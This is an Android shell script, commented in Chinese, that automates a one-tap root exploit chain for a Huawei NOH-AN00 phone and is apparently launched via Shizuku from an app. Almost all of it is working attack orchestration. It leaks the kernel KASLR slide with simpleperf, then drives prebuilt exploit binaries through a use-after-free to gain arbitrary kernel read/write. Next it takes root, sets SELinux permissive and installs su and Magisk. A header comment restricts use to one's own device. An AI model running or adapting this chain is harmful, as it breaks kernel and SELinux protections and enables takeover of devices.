#!/system/bin/sh
# NOH-AN00 设备侧一键提权流程（由「华子提权」App 通过 Shizuku shell 触发）
#
# 说明：本脚本只做流程编排，调用的 exploit / su / Magisk 二进制与
# live_setup_noh.sh 均来自用户提供的原始素材包，未做修改。
# 仅限自有设备安全研究使用。
TMP=/data/local/tmp
LOG=$TMP/onestep.log
: > "$LOG"
say(){ echo "$*" | tee -a "$LOG"; }

say "===== NOH-AN00 一键提权 (设备侧 / Shizuku) ====="
say "[*] uid=$(id -u) selinux=$(getenforce) model=$(getprop ro.product.model)"

# 0) 已有 root？
if [ -x "$TMP/su" ] && "$TMP/su" -c 'id -u' 2>/dev/null | grep -q '^0$'; then
  say "[+] 已有 root: $("$TMP/su" -c 'id' 2>/dev/null)"
  say "[+] 无需重复提权"
  exit 0
fi

# 1) 素材完整性检查（均为素材包提供的现成文件）
say "[*] 检查素材完整性 ..."
for f in nop43499-stock-current nop43499-stock-held-resume-871e nop43499-su-v4 nohslide su live_setup_noh.sh magisk.apk busybox magisk-mount-private; do
  if [ ! -s "$TMP/$f" ]; then say "[-] 缺少 $TMP/$f —— 请先点「释放素材」"; exit 2; fi
done
say "[+] 素材齐全"

# 2) 计算 KASLR slide（使用素材包内的 nohslide 工具）
say "[*] 采集 simpleperf 数据 ..."
rm -f "$TMP/k.data" "$TMP/k.dump"
/system/bin/simpleperf record -e cpu-cycles:k -g -o "$TMP/k.data" --duration 3 \
  -- /system/bin/sh -c 'while true; do true; done' >/dev/null 2>&1
/system/bin/simpleperf dump "$TMP/k.data" > "$TMP/k.dump" 2>&1
SLIDE=$("$TMP/nohslide" "$TMP/k.dump" 2>/dev/null | head -1)
[ -n "$SLIDE" ] || { say "[-] KASLR 计算失败"; exit 3; }
case "$SLIDE" in 0x*|0X*) ;; *) SLIDE="0x$SLIDE";; esac
say "[+] KASLR slide=$SLIDE"

# 3) check-only 身份校验（现成 exploit）
say "[*] check-only 校验目标身份 ..."
"$TMP/nop43499-stock-current" --check-only --target nop-stock --kaslr-slide "$SLIDE" > "$TMP/check.log" 2>&1
tail -3 "$TMP/check.log" | tee -a "$LOG"
grep -q 'selector=nop-stock' "$TMP/check.log" || { say "[-] 目标标记不匹配"; exit 4; }

# 4) fops 阶段（UAF，现成 exploit；失败安全重试）
say "[*] fops 阶段（最多 6 次，失败安全重试）..."
FOPS_OK=0
for attempt in 1 2 3 4 5 6; do
  say "  attempt $attempt/6"
  rm -f "$TMP/nop-fops.log"
  env CVE43499_TP_MM_PAGE_ALLOC=251 CVE43499_TP_MM_PAGE_FREE=254 \
      JER_PAGE_TRACE=1 JER_SHAPING_SENDS=384 JER_RECLAIM_SENDS=128 JER_KEEP_SHAPING=1 \
      nohup "$TMP/nop43499-stock-current" --fops-test --target nop-stock --kaslr-slide "$SLIDE" \
      > "$TMP/nop-fops.log" 2>&1 </dev/null &
  OWNER_PID=$!
  WAIT=0
  while [ $WAIT -lt 90 ]; do
    sleep 2; WAIT=$((WAIT+2))
    grep -q 'stable arbitrary kernel read/write fd=' "$TMP/nop-fops.log" && { FOPS_OK=1; break; }
    kill -0 "$OWNER_PID" 2>/dev/null || break
  done
  [ "$FOPS_OK" = 1 ] && break
  # 进入 UAF 后死亡 = 必须重启，不重试
  if grep -qE 'fops route:|cmp_requeue_pi' "$TMP/nop-fops.log"; then
    say "[!] fops 进入 UAF 后死亡 → 请重启手机后重试"; exit 8
  fi
  grep -q 'JER controlled heap-page prepare failed' "$TMP/nop-fops.log" || {
    say "[!] fops 未知失败 → 请重启手机"; exit 8; }
  say "  安全堆拒绝，换一轮"
done
[ "$FOPS_OK" = 1 ] || { say "[-] 6 轮均失败"; exit 5; }
say "[+] 任意内核读写已建立"

# 5) 解析 keep-alive 参数
for i in $(seq 1 30); do grep -q 'keeping PID ' "$TMP/nop-fops.log" && break; sleep 1; done
OWNER_PID=$(grep -o 'keeping PID [0-9]*' "$TMP/nop-fops.log" | tail -1 | awk '{print $3}')
RW_FD=$(grep -o 'stable arbitrary kernel read/write fd=[0-9]*' "$TMP/nop-fops.log" | tail -1 | sed 's/.*=//')
CARRIER=$(grep -o 'persistent carrier fds: send=[0-9]* recv=[0-9]*' "$TMP/nop-fops.log" | tail -1 | sed 's/.*recv=//')
FAKE=$(grep -o 'JER heap payload:.* fops=[0-9a-fA-F]\{16\}' "$TMP/nop-fops.log" | tail -1 | sed 's/.*fops=//')
BOOTID=$(cat /proc/sys/kernel/random/boot_id)
[ -n "$OWNER_PID" ] && [ -n "$RW_FD" ] && [ -n "$CARRIER" ] && [ -n "$FAKE" ] || {
  say "[-] 参数解析失败，请重启"; exit 6; }
ARGS="$OWNER_PID $RW_FD $CARRIER $SLIDE 0x$FAKE $BOOTID"

# 6) preflight / clone / finish（现成 exploit）
say "[*] preflight ..."
"$TMP/nop43499-stock-held-resume-871e" --stock-finish-preflight $ARGS > "$TMP/pref.log" 2>&1
grep -qE 'stock private kRW attested|STOCK_FINISH_PREFLIGHT' "$TMP/pref.log" || { say "[-] preflight 失败，请重启"; tail -4 "$TMP/pref.log" >> "$LOG"; exit 6; }
say "[+] preflight 通过"

say "[*] clone test ..."
"$TMP/nop43499-stock-held-resume-871e" --stock-clone-test $ARGS > "$TMP/clone.log" 2>&1
grep -q 'STOCK_CLONE_TEST' "$TMP/clone.log" || { say "[-] clone test 失败"; exit 7; }
say "[+] clone test 通过"

say "[*] finish（root + permissive + su）..."
nohup "$TMP/nop43499-stock-held-resume-871e" --stock-finish $ARGS > "$TMP/nop-finish.log" 2>&1 </dev/null &
for w in $(seq 1 100); do
  sleep 3
  grep -q 'STOCK ROOT + FUNCTIONAL PERMISSIVE + SU READY' "$TMP/nop-finish.log" && { REACHED=1; break; }
  grep -qE 'UNSAFE TO CLOSE|functional proof failed' "$TMP/nop-finish.log" && { REACHED=2; break; }
done
[ "$REACHED" = 2 ] && { say "[!] finish 判定不安全 → 请重启"; exit 8; }
[ "$REACHED" = 1 ] || { say "[-] finish 超时"; tail -6 "$TMP/nop-finish.log" >> "$LOG"; exit 9; }
say "[+] root / permissive / su 就绪"

# 7) Magisk live（现成 live_setup_noh.sh）
say "[*] 安装 Magisk live ..."
"$TMP/su" -c "/system/bin/sh $TMP/live_setup_noh.sh all" >> "$LOG" 2>&1

say "===== 完成 ====="
"$TMP/su" -c 'id' 2>/dev/null | tee -a "$LOG"
